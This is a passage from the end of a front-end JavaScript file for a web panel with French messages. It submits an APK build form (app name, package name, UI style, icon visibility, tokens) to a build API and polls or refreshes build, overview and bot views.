        app_name: form.app_name,
        apk_name: form.apk_name,
        ui: form.ui,
        visible_icon: form.ui === 'classic' && form.visible_icon,
        icon_token: buildIconToken,
        token: tokenValue,
      };
      buildSubmitting = true;
      updateBuildSubmitState();
      try {
        await api('/api/build/start', { method: 'POST', body });
        saveBuildDefaults();
        refreshTokens();
        toast('Compilation lancée.', 'success');
        if (window.innerWidth <= 1080) {
          const side = document.querySelector('.build-side');
          if (side) side.scrollIntoView({ behavior: 'smooth', block: 'start' });
        }
      } catch (err) {
        toast(err.message, 'error');
      } finally {
        buildSubmitting = false;
        updateBuildSubmitState();
        if (view === 'build') refreshBuild();
      }
    });

    document.addEventListener('visibilitychange', () => {
      if (!document.hidden) {
        pollNow();
        if (view === 'overview' || view === 'bot') refreshBot();
      }
    });
  }

  loadBuildDefaults();
  updateBuildFormHints();
  bindEvents();
  poll();
})();
